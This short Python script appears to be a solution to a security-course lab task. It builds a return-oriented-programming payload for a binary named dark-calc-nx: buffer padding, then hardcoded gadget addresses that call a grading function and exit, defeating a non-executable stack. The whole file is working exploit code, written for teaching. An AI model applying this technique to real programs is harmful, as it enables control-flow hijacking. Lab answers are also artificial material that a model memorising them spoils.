#!/usr/bin/env python3
"""Task 3: build the payload for attack/dark-calc-nx.

The stack is non-executable, so use ROP to call grade_eval(4):
    ret; pop rdi; ret; 4; grade_eval; ret; pop rdi; ret; 0; exit@plt
The extra ret gadgets keep the stack 16-byte aligned for libc calls.
"""
import sys
from struct import pack


def p64(value):
    return pack("<Q", value)


RET = 0x401636          # ret
POP_RDI = 0x401A33      # pop rdi; ret
GRADE_EVAL = 0x401978
EXIT_PLT = 0x4016E0     # exit@plt

payload = b"A" * 24
payload += p64(RET)
payload += p64(POP_RDI)
payload += p64(4)
payload += p64(GRADE_EVAL)
payload += p64(RET)
payload += p64(POP_RDI)
payload += p64(0)
payload += p64(EXIT_PLT)
payload += b"\n"

sys.stdout.buffer.write(payload)
